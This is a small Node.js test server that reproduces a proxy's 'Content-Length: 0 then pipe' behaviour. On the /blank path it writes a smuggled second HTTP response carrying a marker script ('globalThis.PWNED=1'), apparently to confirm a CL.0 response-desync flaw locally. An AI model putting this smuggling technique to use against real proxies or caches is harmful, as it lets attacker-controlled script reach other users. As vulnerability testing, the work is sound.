// Replicate proxy CL:0 + pipe behavior to test for CL.0 desync on the wire
const http = require('http')
http.createServer((req, res) => {
  if (req.url === '/blank') {
    // mimic: h['content-length']='0'; res.writeHead(...); proxyRes.pipe(res)
    res.writeHead(200, { 'content-type': 'application/javascript', 'content-length': '0' })
    // the "smuggled" upstream body the attacker controls:
    const smuggled =
      'HTTP/1.1 200 OK\r\n' +
      'Content-Type: application/javascript\r\n' +
      'Content-Length: 26\r\n' +
      '\r\n' +
      'globalThis.PWNED=1;void 0;'
    res.write(smuggled)
    res.end()
    return
  }
  res.writeHead(200, { 'content-type': 'text/plain', 'content-length': '5' })
  res.end('hello')
}).listen(3999, () => console.log('node', process.version, 'listening :3999'))
